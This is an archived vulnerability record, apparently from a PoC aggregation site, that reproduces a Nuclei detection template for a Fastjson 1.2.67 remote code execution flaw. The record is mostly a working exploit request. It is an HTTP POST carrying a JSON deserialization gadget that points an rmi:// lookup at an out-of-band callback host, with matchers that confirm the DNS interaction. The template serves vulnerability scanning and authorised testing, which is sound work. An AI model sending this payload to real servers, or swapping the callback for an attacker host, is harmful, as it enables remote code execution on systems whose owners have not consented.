---
title: 'fastjson-1-2-67-rce: Fastjson 1.2.67 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-67-rce.yaml
biupoc_url: https://poc.biu.life/ti/cdLSgSwdrdsD-Z1fP3y50mkrsW5zv8ZsmNnSt41zwReGcPkzzM_1BfHJiIyZfuyyojkxS9mXrYa1j30ybEkrlM3f7VrVUT3uEBYuUBM2gw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-67-rce.yaml
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://s4e.io/tools/fastjson-1-2-67-rce-vulnerability-detection-scanner
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://security.snyk.io/package/maven/com.alibaba%3Afastjson/1.2.67
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fastjson-1-2-67-rce.yaml
- https://knowledge.broadcom.com/external/article/242711/broadcom-api-gateway-fastjson-remote-co.html
---

# fastjson-1-2-67-rce: Fastjson 1.2.67 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cdLSgSwdrdsD-Z1fP3y50mkrsW5zv8ZsmNnSt41zwReGcPkzzM_1BfHJiIyZfuyyojkxS9mXrYa1j30ybEkrlM3f7VrVUT3uEBYuUBM2gw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.67 is susceptible to a remote code execution vulnerability.

## PoC

```yaml
id: fastjson-1-2-67-rce

info:
  name: Fastjson 1.2.67 - Remote Code Execution
  author: zh
  severity: critical
  description: Fastjson 1.2.67 is susceptible to a remote code execution vulnerability.
  reference:
    - https://github.com/tdtc7/qps/tree/4042cf76a969ccded5b30f0669f67c9e58d1cfd2/Fastjson
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 1
  tags: fastjson,rce,deserialization,oast,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"com.ibatis.sqlmap.engine.transaction.jta.JtaTransactionConfig",
           "properties":{
              "@type":"java.util.Properties",
              "UserTransaction":"rmi://{{interactsh-url}}/Exploit"
           }
        }

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: status
        negative: true
        status:
          - 200
# digest: 4a0a004730450220473aa01fbb3afc992168c305cf3e26eb2e9869f36e08f227d6581bf37d5f1e56022100e3dbc8cc963b115e6d1ecc1e65eff8bf5c3a1c8c261a1798814937b59fe4aba2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-67-rce-fastjson-1-2-67-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-67-rce-fastjson-1-2-67-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-67-rce.yaml
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://s4e.io/tools/fastjson-1-2-67-rce-vulnerability-detection-scanner
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://security.snyk.io/package/maven/com.alibaba%3Afastjson/1.2.67
- https://nvd.nist.gov/vuln/detail/cve-2022-25845
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fastjson-1-2-67-rce.yaml
- https://knowledge.broadcom.com/external/article/242711/broadcom-api-gateway-fastjson-remote-co.html
